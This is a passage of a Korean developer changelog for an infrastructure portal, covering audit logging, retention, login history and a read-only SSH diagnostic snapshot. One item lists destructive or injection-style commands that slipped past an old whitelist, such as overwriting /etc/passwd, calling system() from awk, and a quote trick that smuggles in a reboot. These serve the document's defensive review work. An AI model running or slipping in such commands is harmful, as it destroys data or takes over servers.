  ④ 색인은 관리자 판본 하나를 30초 공유하고 범위 · 가림은 응답 때 건다(사용자별 색인 금지 — 캐시 키 실수로 새는 것을 막는다). 응답 캐시(memoJson)는 두지 않는다. 검색어 256자 상한(넘으면 아무것도 맞지 않음) · 정규식 없는 선형 일치.
  ⑦ v2.928 — **VM 태그 · 사용자 지정 속성으로 찾기는 그 값이 보이는 화면(`vm-tags` 도구)을 쓸 수 있는 계정만**(`accessPlan.tagsSearchable` — tools ∧ `userToolAllowed('vm-tags')`, 아니면 태그 칸을
     일치에서 뺀다 · 표지 `tags` 도 싣지 않는다). 메모(annotation)는 inv.vms 의 '메모 포함' 과 같은 값이라 vm 종류로 충분하지만 본문은 응답에 싣지 않는다(`_notes` 는 검색 키).
     `recent=`(클라이언트가 보낸 최근 장비 id)는 **이미 보이는 행의 순서에만** 쓴다 — 행을 더하거나 범위 판정에 쓰지 않는다. 색인 실측(`index` · 전체 행 수)은 관리자 판본(∧ 전체 범위)에게만.
  회귀 `server/test/invSearch2909.test.js` 21건 · 변이 22건 중 21 잡음(살아남은 1건은 `visible()` 의 이중 방어 줄 — 동등 변이) · 반증 1인 결과와 조치는 docs/design/inventory-search/README.md §7.4.
- **v3.102 — 감사 미들웨어(`audit.js auditMiddleware`)는 변경 요청의 실패 · 거부 · 오류도 남긴다**(사용자 '엣지에서 사용자가 추가/수정/삭제 등의 모든 작업을 기록').
  결과 판정은 `auditResultOf` 하나(2xx·3xx ok · 401·403 denied · 그 밖 4xx fail · 5xx error · ~~**429 는 남기지 않음**~~ → v3.111 A5 정정: 429 도 denied(상태 429)). 성공 줄은 예전 모양 그대로(result 칸 없음 = 성공).
  ① 실패 줄은 로그인한 아무 계정이나 만들 수 있다 — **합치기 열쇠는 원 경로가 아니라 라우트 모양**(`req.baseUrl + req.route.path`, 없으면 '(없는 경로)').
     원 경로로 되돌리면 경로를 바꿔 가며 요청마다 한 줄 → 분당 1,800줄로 AUDIT_MAX(2만 줄)를 11분에 채운다(반증 F1 실측). action 칸도 1,000자 상한(15KB 경로 한 번이 16KB 줄이었다).
  ② 사용자당 창(60초)마다 `AUDIT_FAIL_PER_USER`(30)줄 — 넘친 건은 '상한 초과' 칸에 센다. ③ **센 건수는 버리지 않는다** — 창이 끝날 때(unref 타이머) · 칸을 밀어낼 때
     '합친 기록' 한 줄로 쓴다(반증 F2: 같은 실패가 다시 와야만 밝히던 판은 멈추거나 밀리면 조용히 사라졌다). ④ 라우트가 그 요청에서 `logAudit`/`logAuditMany` 를 불렀으면
     자동 실패 줄을 더하지 않는다(AsyncLocalStorage 표지 — 보안 자료 가져오기 '(실패)' 같은 사유 줄과 두 줄이 됐다). 성공 줄에는 이 표지를 쓰지 않는다(예전 규칙 — `res.locals.auditDetail`).
  ⚠ 남은 것(문서의 '남아 있다' — 다음 점검 후보): ~~`/api/svcmon` 은 `requirePerm` 이 미들웨어 **앞**이라 그 403 은 남지 않는다 · `/api/insights` · `/api/capacity` 마운트에는 미들웨어가 없다
  (insights 쓰기는 라우트가 직접 남김 — 붙이면 성공 줄이 두 줄) · 엣지 감사 줄을 중앙으로 모으는 경로는 없다(구조 제안서 4판 '작업 기록 전수' 2차)~~ → v3.111 에서 정정(인증 앞 단계 기록 ·
  insights 는 auditRouteOwnedMiddleware · capacity 는 쓰기 경로 0 을 시험이 고정 · 엣지 수집은 v3.106) — 아래 v3.111 항목. 회귀 `test/auditAllResults3101.test.js`(변이 10/10).
  ⑤ **결정 D11(쓰기 + 민감한 조회)**: GET 중 내보내기 · 내려받기(`auditSensitiveRead` — 끝 .csv · .xlsx · .txt · .zip · .ndjson · '/csv' · '/xlsx' 조각 · '/export' · '/download', 견본 sample · template 제외)도 남긴다.
     판정 전 **소문자 · 끝 '/' 제거**(express 는 대소문자 · 끝 슬래시를 가리지 않는다 — '/X.CSV/' 로 기록을 피했다, 반증 1 재현). 성공 줄도 같은 합치기 창을 지난다(반증 4 — 되풀이 내려받기로 기록 밀어내기).
     라우트가 그 요청에서 직접 남겼으면 성공 줄도 더하지 않는다. 합치기 창 판정은 `inRetryWindow`(벽시계가 뒤로 가도 창이 늘지 않는다 — leftover128 A0).
  ⑥ **결정 D12(보관 3년)**: 줄 수 상한으로 잘리는 줄은 `audit-archive/audit-YYYY-MM.ndjson` 로 옮기고(**붙인 줄까지만** 자른다 — 붙이기 실패 시 나머지는 지금 파일에 남기고 경고, 반증 5),
     `AUDIT_RETENTION_DAYS`(기본 1,095) 지난 달만 지운다 — **한 번에 가장 오래된 한 달 · 가장 최근 보관 달보다 120일 넘게 앞선 시각이면 시계를 의심해 지우지 않음 · 지운 일은 감사 줄**(반증 2 재현: 시계가 4년 튀자 전부 삭제).
     달 이름은 01~12 만 · 2000년 전 · 미래 줄은 지금 달 파일로(반증 3). 화면 설정 › 감사 로그 아래 '보관 파일' 목록 · 내려받기(`/admin/audit/archive` — /audit 와 같은 게이트). 회귀 `test/auditRetention3101.test.js`(변이 11/11).
     ⚠ 남은 것: ~~보관 폴더는 포탈 백업(.json · .env 화이트리스트)에 들어가지 않는다~~(v3.111 A14 정정 — 백업 폴더 backups/audit/ 에 압축 사본) · 정리가 드문(쓰기가 적은) 포탈은 보관 달이 오래돼 시계 의심 규칙에 걸려 기간이 지나도 지우지 않는다(더 남기는 쪽) ·
     ~~`/api/insights`(하드웨어 내보내기) 는 미들웨어가 없어 D11 기록 밖~~ → v3.106 정정: 성공은 라우트가 직접 남기고 있었고(`fleet.hardware.export`), 빠진 것은 **실패 · 거부**였다 —
     `/api/insights` · `/api/capacity` 마운트에 `auditSensitiveReadMiddleware`(민감 조회만 · 끝 조각 '…-export' 포함 · 전역 판정식은 넓히지 않음 — 회귀 `edgeAudit3106`) · 콘솔 도구(user-admin)와 포탈이 동시에 정리하면 같은 줄이 두 번 옮겨질 수 있다(줄이 빠지지는 않는다).
- **v3.111 — 작업 기록 설계 정렬**(구조 제안서 4판 '법인 포탈 작업 기록(전수)' · 결정 D11 '쓰기 + 민감한 조회' · D12 '3년 보관' — 발견 목록 A1~A19 중 A16 · A17 을 뺀 것).
  **정정(과장 서술)**: v3.102 릴리스 노트와 이 문서는 '실패(4xx) · 거부(401 · 403) · 오류(5xx)까지 남긴다' 고 적었지만, 실제로는 **감사 미들웨어 앞에서 끝난 요청** —
  인증(401) · OTP 미등록(403) · 마운트 권한 requirePerm(403) · 전역 요청 제한(429) · 본문 파서(400 · 413) · 봉인 값 거름(400) — 은 한 줄도 남지 않았다(그 401 · 403 이 거부의 대부분이다).
  `/api/auth` · `/api/insights` 마운트의 쓰기 실패 · 거부도 남지 않았다. 고친 것:
  ① A4 · A5 · A7: `audit.js auditEarlyMiddleware`(index.js 전역 요청 제한 **앞**) — 감사 미들웨어가 붙지 않은 채 끝난 쓰기 · 민감 조회의 거부 · 실패를 같은 합치기 창으로 남긴다
     (열쇠 '(인증 앞 단계)' + 상태 — 경로를 바꿔 줄을 늘리지 못한다). 기계 경로(/api/central · collector · bm-events · v1 · health)는 뺀다. 429 는 denied(상태 429).
     AUDIT_SKIP 경로도 **실패 · 거부는 남긴다**(건너뛰는 것은 성공 줄뿐 — 예전 반대 고정 시험을 뒤집었다). 로그인(POST /auth/login)은 라우트가 모든 결과를 직접 남겨 미들웨어가 더하지 않는다.
  ② A3: `/api/auth` · `/api/insights` 에 `auditRouteOwnedMiddleware`(라우트가 그 요청에서 남겼으면 성공 줄을 더하지 않음 · 실패 · 거부는 남김). 엣지가 받는 중앙 PUSH 업그레이드 설치도 기록.
     회귀 `test/auditCoverage3111.test.js` — index.js 마운트 표 전수(사용자 라우터는 감사 미들웨어 · 기계 경로는 근거 목록) + 라우터 스택 순회(감사 없는 마운트의 쓰기 경로 = 근거 목록과 정확히 같음 · 수집기 명령은 경로마다 기록 여부 고정).
  ③ A1 · A2: 줄에 `before` · `after`(바뀐 칸만 · JSON 글자 · 상한 2,000자) · `reason`(요청 본문의 선택 칸 · 300자) — 판정 하나 `server/src/auditChange.js auditChangeFields`
     (비밀 칸은 `edgelog/redact.js isSecretKey` + 봉인 값 enc$ — 값 없이 '(바뀜)', 삭제는 '(비밀)'). 적용: 사용자 생성 · 수정 · 삭제 · 비밀번호 · 로그인 차단 · OTP · 기능 권한 매트릭스 · 사용자별 재정의 ·
     DataCenter 등록 · 수정 · 삭제 · vCenter→DataCenter 할당 · **vCenter→데이터센터 연결(결정 D6 — vCenter 마다 한 줄 + 전→후 · 예전 20건 잘림 제거)** · 장비→데이터센터 연결 · 스토리지 · SAN 스위치 · PDU 등록부.
     라우트는 `res.locals.auditChange` 로도 미들웨어 줄에 실을 수 있다. 중앙 정제 화이트리스트 · 화면(전 · 후 값 접기)에도 같은 칸.
     **남은 경로는 시험이 목록으로 고정**(`auditCoverage3111` NO_CHANGE_BASELINE — 라우트 파일별 '전 · 후 값 없는 logAudit 호출 수' · 늘면 실패 · 줄면 숫자를 낮추라고 실패 = 줄기만).
  ④ A6: 합친 줄에 대상 목록(20) · IP(10) · 넘친 대상 수 · 첫 · 마지막 시각. A18: 한 요청(또는 묶음 호출)이 남긴 줄은 같은 `batch`(12자리 16진수).
  ⑤ A8: 응답 머리 `Content-Disposition: attachment` 면 경로 모양과 상관없이 내려받기로 남긴다(`isAttachmentResponse` — inline 은 아님). 시험이 첨부를 만드는 소스 전수가 감사 마운트 아래인지 고정
     (예외: util/zip.js 는 호출처를 따로 · dlsource.js 공개 업그레이드 번들).
  ⑥ A9: 원격 콘솔 WS(`proxy/remoteAudit.js auditRemote`) — 업그레이드 거부 · 매핑 없음 · 접근 거부 · 세션 상한 · 연결 실패 · **연결 수립**을 대상(매핑 id → 호스트:포트) · 원격 계정 이름과 함께.
     ws-ticket · rdp-ticket 줄에도 대상(화면이 본문에 싣는 mappingId). 예전 WS 기록은 0건이었다.
  ⑦ A10: 줄마다 `prev` = 앞 줄 원문의 sha256(옛 줄과 호환 · 콘솔 도구가 붙인 줄 · 줄바꿈 없이 끝난 조각 뒤에도 잇는다). 관리자 '이음 검사'(GET /admin/audit/verify — 보관 → 지금 파일).
     중앙은 엣지 원문으로 이음을 대조해 끊김(brk) · 새로 시작(rst) · 커서 잃음(lost)을 엣지별로 세고 화면이 경고한다. prev 는 중앙 저장 줄에 싣지 않는다(대조에만).
  ⑧ A11: 중앙 엣지 기록을 **법인별로 묶어** 본다(GET /admin/audit/corps/:corp · 근거 `central/edgeAuditCorp.js` — 수집 서버 등록부의 법인 매칭 · 엣지가 맡은 vCenter 의 DataCenter, 둘 다 없으면 '법인 모름').
  ⑨ A12: GET /admin/audit?from&to — 보관 파일까지(시간 기준 양보 · 512MB · 맞은 줄 5만 · 기간 1,157일 상한 · partial · capped · unreadable 를 밝힘). 키 변경 기록 접두 조회도 보관 파일로 이어 찾는다.
  ⑩ A13: 엣지 첫 전송은 보관 기간 안의 보관 파일부터. 예전 판 커서 엣지는 중앙이 알려 준 firstAt 보다 앞선 보관분을 한 번 보낸다(backfill — 묶음 안에서만 이음 대조 · 끝나면 커서 bf=1).
  ⑪ A14: 정기 백업이 작업 기록(지금 · 달별 보관 · 중앙의 엣지 기록)을 `backups/audit/<경로>.gz` 로 복사(바뀐 것만 · manifest sha256 · 원본이 지워져도 사본은 남김 · 보관 기간이 지난 달만 지움).
     **복원하지 않는다**(추가 전용 기록 — 옛 사본으로 덮으면 그 뒤 기록이 사라진다). 설정 번들에는 섞지 않는다.
  ⑫ A15: AUDIT_RETENTION_DAYS 하한 1,095일(작은 값은 무시하고 경고 · 정리 함수 · 사본 정리 · 중앙 엣지 기록 정리도 같은 하한).
  ⑬ A19: 엣지가 묶음마다 보내기 상태(남은 줄 · 연속 실패 · 마지막 실패 · 커서 잃음 · 보관분 보내기)를 싣고, 보낼 줄이 없어도 빈 묶음으로 올린다 — 중앙 정제(아는 칸 · 유한 수 · 시각은 수신 시각으로 자름) 뒤 엣지별 표시.
  회귀: `test/auditCoverage3111.test.js` 16 · `test/edgeAuditChain3111.test.js` 8 · `test/backupAudit3111.test.js` 2 · 갱신 `auditAllResults3101` · `datacenterSite3103` · `wsTicket132`(서버 · 웹) · 웹 `views/auditEntryText.test.js`.
  기존 시험 단언 갱신(뜻은 그대로): `localCollectorEdge3911` · `svcmonSettingsSyncFix31814`('/api/auth' 앞 auditRouteOwnedMiddleware 는 인증이 아님 — 인증 미들웨어는 여전히 막음) · `securityAudit2026-08-17`(handleConnection 에 { ip }) · `settingsUnreadSweep112`(PDU 삭제 핸들러 길이 창 260→420 — 전 값 조회 줄) · `edgeAudit3106` · `collectWorkerReadonly` · 웹 `audit2611d` · `remote/wsTicket132`.
  변이 30건 중 30 잡음(1건은 처음 살아남아 — 보관분 줄에 이음이 없어 대조가 비었다 — 시험을 보강).
  **남긴 것**(타협 · 다음 점검 후보): 사유 **화면 입력칸은 없다**(API 본문 reason 만) · 전 · 후 값 없는 logAudit 호출이 아직 515개(128파일 · 실행 · 내보내기 · 시험이 대부분 — 목록으로 고정) · 미들웨어 자동 줄(라우트가 직접 남기지 않는 쓰기)에는 전 · 후 값이 없다 ·
  중앙이 엣지 대신 하는 작업(collector 명령)의 엣지 쪽 기록은 일부 경로만(5단계 몫) · WS 줄의 IP 는 소켓 주소(프록시 뒤면 프록시) · 인라인 이미지 첨부(inline)는 기록하지 않는다 ·
  보관 파일로 옮긴 뒤 자르기 전에 죽어 같은 줄이 두 번 붙으면 이음 검사가 그곳을 끊김으로 보인다(거짓 경보 — 빠지는 쪽보다 낫다) · 백업 사본의 sha256 은 복사 뒤 다시 읽어 구해 그 사이 지금 파일이 자라면 사본과 다를 수 있다 ·
  A16(시계 의심 규칙 — 덜 지움) · A17(중앙 엣지 기록 256MB/달 상한)은 사용자 결정 대상이라 그대로.
  **반증 1~3차(v3.111 안에서 고침 — 회귀 `test/auditRefute3111.test.js` 15 · 변이 전부 잡음)**: ① 보관분 보내기 기준 시각을 커서 `bfUntil` 로 고정(한 주기 예산을 넘으면 나머지를 빠뜨리고 '끝남') ·
     ② 커서 파일을 잃으면 중앙 `lastHash` 로 자리를 되찾음(3년치 재전송 · 되찾으면 bf:1) · 마지막 줄이 엣지에 없으면 지금 파일만 '잃음' 으로 · **줄이 0 이어도 잃음 상태 · lostAt 을 한 번 올림**(3차) ·
     ③ 요청 문맥(ALS)이 타이머로 새어 다른 요청 줄에 묶음 · 사유가 붙던 것(응답 뒤에는 같은 사용자 줄만) · ④ 부분 읽기가 최신 쪽을 버리던 것(오래된 파일부터 버림 · skipped) ·
     ⑥ 이음 검사 조각 · 동시 1건(409) · ⑦ 비밀번호만 바꾼 저장의 '(바뀜)' — **스토리지는 등록부가 실제로 저장한 키(changedSecrets)만**(3차 — 비아이실론 opPassword · 계정 없이 보낸 값은 아님) ·
     ⑨ 키 변경 기록 조회의 보관 파일 결과 기억(크기+mtime) · ⑩ 엣지 주기(intervalMs 1초~1일) 정제 · 백업 사본은 백업 사슬 밖에서 · 읽을 크기를 처음 stat 으로 고정.
     **남긴 것(추정 · 드묾)**: 보관분 보내기 도중 커서 파일을 잃고 되찾으면 bf:1 로 나머지 보관분을 보내지 않는다 · 엣지 시계가 뒤로 간 뒤 기간 조회가 지금 파일 첫 줄 시각으로 그 파일을 건너뛸 수 있다.
- **v2.912 — 로그인 기록(설정 › 로그 › 최근 로그인 · 로그인 횟수)은 감사 로그가 아니라 `security/loginHistory.js` 하나로 센다.**
  ① 감사 로그(`audit.ndjson`)는 모든 관리 작업과 함께 **줄 수 상한**(AUDIT_MAX)으로 잘린다 — 기간 집계(최근 1달 · 사용자 정의)에 쓰면 밀려난 로그인이 '0 회' 로 보인다.
     로그인 성공은 `routes/auth.js` 토큰 발급 직후 `recordLoginSuccessEvent` 가 `login-history.ndjson` 에 한 줄 덧붙이고(366일 · 10만 줄), 파일이 없는 첫 기동에만
     감사 로그의 `action === '로그인'` 줄(정확히 일치 — '로그인 실패'·'로그인 차단(잠금)' 아님)을 옮겨 온다. 새 로그인 경로(SSO 등)를 만들면 여기에도 기록할 것.
  ② 기록이 닿지 않는 구간은 0 이 아니다 — 구간 시작이 가장 오래된 기록보다 앞이면 `partial`, 기록이 없으면 전부 partial, 파일을 못 읽으면 `loadError` 를 화면이 밝힌다.
  ③ `GET /api/admin/login-history` 는 감사 로그와 같은 문지기(adminOnly + 범위 계정 403)이고 데모 계정 READ_DENY 다. 기간 질의는 `parseLoginRange`(배열 · 한쪽만 · 역순 · 미래 거부).
  회귀 `server/test/loginHistory2912.test.js`(실제 POST /api/auth/login · 라우트 게이트) · 웹 `web/src/views/loginHistoryText.test.js`.
- **v2.913 — 기능 사용 추적(설정 › 사용자 › 기능 사용 현황)의 수신은 viewer 도 쓰는 POST 이고, 그 예외의 조건은 셋이다.**
  ① `POST /api/usage/track` 은 `POST /tool-usage` 와 같은 '자기 화면 사용 기록' 예외다(requireRole 없음 · AUDIT_SKIP) — 계정은 **`req.user` 로만**
     적고(본문 계정 칸 무시) · **아는 화면 키만**(`usage/keys.js` — 웹 TABS · Settings SUB · 콘솔 PAGES 와 소스 대조 테스트) · 계정당 분당 상한 · 데모 · 제외 계정은 버린다.
     새 '모든 계정이 쓰는 POST' 를 만들면 이 셋을 같이 갖출 것.
  ② 조회 · 설정 · CSV · 지우기는 `adminOnly + requireSettingsOwner`(소유자 ∧ 전체 범위 — 전 법인 사용자의 개인 활동 기록) · 지우기는 `reauth`(본인 OTP) · 데모 READ_DENY.
     미인증 `/auth/config` 에는 고지 **문구 하나**만(계정 · 수치 금지).
  ③ 라우트가 감사 줄에 '무엇이 어떻게' 를 남기려면 `res.locals.auditDetail`(문자열)을 세운다 — `auditMiddleware` 가 같은 줄의 detail 로 싣는다.
     쓰기 경로를 AUDIT_SKIP 에 넣어 두 줄을 피하지 말 것(데모 계정 쓰기 차단이 그 목록을 '읽기성 POST' 로 본다).
  회귀 `server/test/featureUsage2913.test.js` · 웹 `web/src/usageTracker.test.js` · `web/src/views/featureUsageText.test.js` · 설계 `docs/design/feature-usage/`.

- ⚠⚠ **v2.923 — 베어메탈 진단 스냅샷(`POST /api/tools/bm-usage/perf/:key/snapshot`)은 원격 명령 실행 경로다 — 규약 10개를 테스트가 하나씩 고정한다**
  (`bmusage/snapshot/{command,run}.js` · `routes/api/bmUsage.js bmSnapshotRun · bmSnapshotRead` · `routes/collector.js /bm-usage/snapshot(s)` · `central/bmUsageEdgePull.js runEdgeSnapshot`.
  회귀 `server/test/bmPerf2923Snapshot.test.js`(실제 api 라우터 + 엣지 collector 라우트 포함) · 변이 검증):
  ① **명령은 상수 하나**(`SNAPSHOT_COMMAND` — 함수가 아니라 값). 서버 이름 · 키 · 주소 · 사유 · 실행자 · 설정값(상위 N · 줄 수)을 명령에 넣지 않는다 — 설정은 파서가 결과를 자를 때만 쓴다(테스트가 악성 이름 · 사유로 SSH 에 간 명령 === 상수를 대조 · `exec(` 인자 스윕).
  ② **읽기 전용 · 대상에 파일을 쓰지 않는다** — /proc/<pid>/io 두 표본의 차이는 awk 메모리에서 계산(임시 파일 없음) · 리다이렉트는 /dev/null 만 · rm · kill · tee 0.
  ③ **sudo · su · pkexec · doas 자동 시도 0**(소스 스윕) — 권한이 없으면 그 칸은 ‘권한 부족 · 확인 불가’(/proc/<pid>/io 읽힌 수 < 전체 · dmesg_restrict) — 0 으로 두지 않는다.
  ④ **프로세스 인자 · 환경 0** — ps 는 comm · /proc/<pid>/comm 만(cmdline · environ 금지 — 인자에 비밀번호가 흔하다).
  ⑤ **출력 상한 세 겹** — 구획마다 head/tail · cut · 전체 `head -c SNAPSHOT_OUTPUT_MAX`(256KB · sshExec 4MB 보다 훨씬 작게) · 파서 줄 수 · 길이 · 설정 상위 N. 잘리면(END 없음) 뒤 구획은 missing.
     **보관 상한(64KB)** 은 `fitSnapshotResult` 가 큰 칸부터(커널 로그 오래된 줄 → iDRAC 문장 → ss → 프로세스 표) 덜어 맞추고 `trimmed` · `dmesgDropped` 로 밝힌다 — 예전에는 결과를 통째로 `{truncated}` 로 바꿔 다시 열면 전 칸이 ‘받지 못함’ 이었다(반증 R4).
     **표지는 위조되지 않게**(반증 R6 — 수집 명령 R1 과 같은 규칙): 줄 머리 정확 일치 · `SNAPSHOT_SECTIONS` 순서에서 뒤의 표지만 · 재개방 금지 · 커널 로그 줄은 `d:` 접두. dmesg ‘권한 부족’ 은 dmesg 자신의 오류 줄(`dmesg:`)만 본다(반증 R5 — 커널 메시지 안의 ‘Permission denied’ 는 실제 오류).
  ⑥ **권한**: 실행 = `writeRole`(operator 이상 — viewer 403) + tools · 조회 밖 404(존재 은닉) → **쓰기 범위 밖 403 무조건**(server/CLAUDE.md v2.733 함정 — 조회 무제한 + writeVcenters 계정) · 사유 2~300자 필수(400) ·
     보관분 조회는 tools + 조회 범위(실행 권한과 다르다) · 실행자(by)는 관리자에게만 · 비관리자에게는 dmesg · ss · 이벤트 · 사유의 IPv4 를 가린다.
  ⑦ **서버당 동시 1건**(실행 노드의 실행 중 집합 — 검사와 등록 사이에 await 없음 · 중앙 대행도 같은 키 중복 전송을 막는다 · 409) · **법인당 24시간 상한**(실행 노드 설정 `snapshot.dailyCorpMax` · 429) —
     ⚠ 상한은 **보관 행 + 실행 중** 으로 센다(반증 R2: 같은 법인 서로 다른 서버 6대를 동시에 누르면 상한 2 에 6건이 돌았다). 법인별 실행 중 수를 **동기적으로 예약**하고, [세기 → 검사 → 예약] 과 [보관 행 쓰기 → 해제] 를
     법인 잠금 안에서 한다(세기와 해제 사이 틈 없음 · SSH 는 잠금 밖) · 보관 목록 · 조회도 7일 밖 행은 내지 않고 폴러 주기 정리가 지운다(반증 R3 — 예전에는 실행할 때만 지웠다) ·
     **보관 DB 를 못 열면 실행하지 않는다**(상한을 셀 수 없다 — 503). 실패한 시도도 보관 · 상한에 센다(SSH 세션을 열었으므로).
  ⑧ **SSH 는 공용 경로** — `withSsh`(호스트키 확인 S-01) + `withDeadline`(세션 시한 50초 > 연결 15 + 명령 30 — 시한이 세션을 실제로 끊는다) · 인증 실패는 **주기 수집과 같은 가드 · 같은 식별자**에 기록(`poller.recordOsAuthOutcome` — 계정 잠금 방지) ·
     성공은 정지를 푼다 · 수동 실행은 정지 중에도 막지 않는다(규칙 3 — 결과가 ‘정지 상태였다’ 를 말한다) · 호스트키 거부 · 시한은 인증 실패가 아니다.
  ⑨ **감사 로그** — 중앙 `bm-usage.snapshot`(실행자 · 사유 · via · code · id) · 엣지 `중앙 대행 진단 스냅샷`(central-portal:<계정 — 글자 제한>). 사유 · 실행자는 명령에 들어가지 않는다.
     사유는 `cleanReason` 이 C0 · C1 제어 · 양방향 제어(U+202A~202E · U+2066~2069 — 감사 화면 글자 순서 뒤집기) · 폭 없는 문자를 뺀다(반증).
     (기록 — 반증 E) 이 쓰기 경로는 감사가 두 줄이다: `auditMiddleware` 의 자동 줄 + 라우트의 `logAudit`(무엇이 · 어떻게). 같은 파일 port-map · purpose 와 같은 기존 패턴이라 고치지 않았다 · ip 는 `req.ip`(기존 패턴).
  ⑩ **엣지 대행 계약** — 같은 url · 같은 토큰(tokenFirst + 4kb 파서) · POST 재전송 0(retries 0) · 엣지는 자기 대상 목록 밖 키를 not-found · 업무 결과는 200 + code(중앙이 HTTP 로 옮긴다) · 중앙 정제 `sanitizeSnapshotBody`(아는 필드 · 상한 · enum 밖 code/상태 차단) ·
     결과는 엣지 7일 보관 · 중앙은 받기만(복제 적재 없음) · 다른 서버 키로 id 를 읽지 못한다.
  iDRAC 쪽은 명령이 아니라 **이미 가진 값**(인벤토리 SEL/LC 최근 5 · 센서 순간값 · 전력 최신 — Redfish 호출 0). 튜닝 탭에는 **쓰기 경로 자체가 없다**(sysctl -w · tuned-adm profile · ethtool -G 0 — 소스 스윕).
  ⑪ **GET 에 writable**(반증 W4 — server/CLAUDE.md v2.733): 보관분 목록 · 용도 보기 응답에 쓰기 범위(`inUserWriteScope`)를 싣고 화면이 실행 · 태그 칸을 잠근다(서버는 그대로 403). 응답 캐시 키(opsKey)에 **쓰기 범위 서명**을 넣었다 — 조회 범위 · 역할이 같고 쓰기 범위만 다른 두 계정이 캐시를 나누면 writable 이 샌다.
  ⑫ **덮어쓰기 scope(반증 R10)**: `PUT /tools/bm-usage/tuning/overrides` 의 scope 는 'all' 또는 vCenter id 형식이면서 Object.prototype 이름이 아닌 것만 · 맵은 null 프로토타입 · 읽기는 Object.hasOwn — 예전에는 ‘toString’ 이 ok:true 인데 저장되지 않고 전역 내장 함수 객체를 고쳤다(재현).
- ⚠⚠ **리눅스 성능 6단계 — 비교 · 주석 · 세트 · 목표선 · 수집 건강의 권한 · 범위 · 감사(새 쓰기 경로는 주석 · 세트 · 목표 · 5대 집중뿐 — 원격 명령 실행 경로는 없다)**
  (`routes/api/{bmCompare,bmAnnotations,bmPlaybookSlo,bmCollectHealth}.js`. 회귀 `server/test/bmPerfStage6{Compare,Annot,PlaybookSlo,Health}.test.js` — 실제 api 라우터 · 변이 28건 전부 잡힘):
  ① **비교 조회**(tools): 범위 밖 · 없는 서버는 둘 다 `none`(존재 은닉) · **법인 간 허용(`cross=1`)은 전체 범위 계정만** — 범위 계정이 보내면 404(기능 은닉 · 화면에 토글 없음) · 비관리자는 이름 가림(주소 매처).
  ② **5대 동시 집중**(`POST /compare/focus` — writeRole + tools): 키를 전부 먼저 해석(하나라도 없음 · 범위 밖 → 404, 아무것도 시작하지 않음) → **쓰기 범위 하나라도 밖이면 403 전부 거부**(v2.733 함정 — 조회 무제한 + writeVcenters) →
     서버마다 5단계 `focusStartResolved`(사유 필수 · 법인 상한 · 인증 정지 거부 · 감사 `bm-perf.focus` origin `compare`). 사유는 한 번 받아 모든 서버에 같이 쓴다.
  ③ **운영 주석**: 조회 tools — 주석의 법인이 **전부** 조회 범위 안일 때만 보인다(귀속 없음은 범위 계정에 숨김) · 쓰기 writeRole — 조회 밖 404 → 쓰기 밖 403(서버 대상은 대상 해석의 법인 · 법인 대상은 알려진 법인만) ·
     고침 · 삭제는 **작성자 또는 관리자**(자동 주석 `system` 은 관리자만) · 삭제는 흔적(본문 · 연결을 비운다) · 감사 `bm-perf.annotation`(op · 종류 · 본문 앞 120자) · 응답에 서버 키를 싣지 않는다(요청한 토큰만 `includes` · 이름은 비관리자 가림).
  ④ **비교 세트**: 사용자별(남의 세트를 읽거나 지우지 못한다) · 범위 계정은 `cross` 세트 저장 400 · 쓰기 writeRole · 감사 `bm-perf.compare-set`.
  ⑤ **목표선 설정**: 저장 `PUT /tools/bm-usage/slo` = admin + `requireSettingsOwner`(소유자 ∧ 전체 범위) + tools · 형식 밖 400(모르는 지표 · 기준 · 연산 · Object.prototype 이름) · 감사 `bm-perf.slo`(바뀐 범위 요약) ·
     조회는 tools — 범위 관리자는 보이는 서버의 개별 목표만 · **비관리자는 서버 키(주소일 수 있다)를 받지 않고 개수만**(`serversHidden`).
  ⑥ **수집 건강**(admin/operator + tools — 설계 ‘관리자와 운영자’): 범위 계정은 자기 법인 행만 · 다른 법인 서버가 섞인 노드 값(주기 · 동시성 · SSH · DB · 추이 · 며칠째)은 `nodeHidden` · 보이는 법인이 없는 노드는 개수만 · 마지막 당김 사유 원문 없음.
  ⑦ **진단 플레이북은 실행 경로가 없다**: 카탈로그 · 서버별 응답 모두 `executes:false` · 라우트는 GET 뿐 · `bmusage/playbooks.js` 는 SSH · exec 모듈을 import 하지 않는다(테스트가 소스로 확인) ·
     명령 줄은 **검토된 읽기 전용 목록에 글자 그대로 있는 줄만**(`READONLY_COMMANDS` 정확 일치 — 반증 F6: 예전 도구 화이트리스트는 `dnf history undo` · `ss -K` · `sort -o /etc/passwd` ·
     `awk 'BEGIN{system(…)}'` · `grep "a\" # " ; reboot`(이스케이프 따옴표가 주석 자르기를 속임 — bash 실측 실행) 등 17건을 통과시켰다) 싣고, 자리표시 값은 이름 화이트리스트(셸 의미 문자 금지) —
     복사한 사람이 서버에서 그대로 붙여 넣어도 쓰기 · 재시작 명령이 되지 않게. 목록에 더할 줄은 `lintCommand`(도구별 허용 인자)를 통과해야 한다(검토 보조 — 보증은 목록).
  ⑨ **가림 판정기는 하나**(반증 F11): 엣지 위임 서버 이름이 실리는 응답(비교 · 운영 주석)은 `bmUsage.perfAddressMatcher`(이 노드 대상 · 등록부 + 엣지 보관분 idracHost · osHostName)로 가린다 —
     주석 목록이 엣지 호스트명(FQDN)을 비관리자에게 그대로 보내던 것을 막는다(응답은 `addressHidden:true` 라고 말하면서 원문을 실었다).
  ⑩ **범위 계정의 수집 건강 노드 상태**(반증 F8): 노드 값을 숨긴 노드는 상태도 숨기고(`hidden`) 법인 행은 그 법인 값으로 판정 — 다른 법인의 인증 정지가 ‘기준 밖’ 으로 새지 않는다.
  ⑧ **공유 링크는 권한을 주지 않는다**: 해시(`#/tools/bm-usage/share?…`)에는 보기 상태만 — 여는 사람의 권한 · 범위로 다시 조회한다(없으면 ‘찾지 못함’ — 존재 여부를 말하지 않는다). 캡처 PNG 는 브라우저가 화면을 그린 것(서버 경로 없음).
- ⚠⚠ **리눅스 성능 7a단계 로그 분석의 권한 · 범위 · 가림(읽기 전용 — 새 쓰기 경로는 없다. 설정 · 규칙 저장은 5단계 perf-rules 하나)**
  (`routes/api/bmLogs.js` · `central/bmLogsPull.js` · `edgelog/redact.js redactSystemLogLine`. 회귀 `server/test/bmLogs7a{Route,RoundTrip,Rules}.test.js`):
  - 경로는 `/tools/bm-usage/perf/:key/logs` · `/tools/bm-usage/logs`(도구 키 ‘bm-usage’ 그대로 — toolGate 집행 · 테스트가 `toolKeyForPath` 로 고정) · `tools` + vCenter scope.
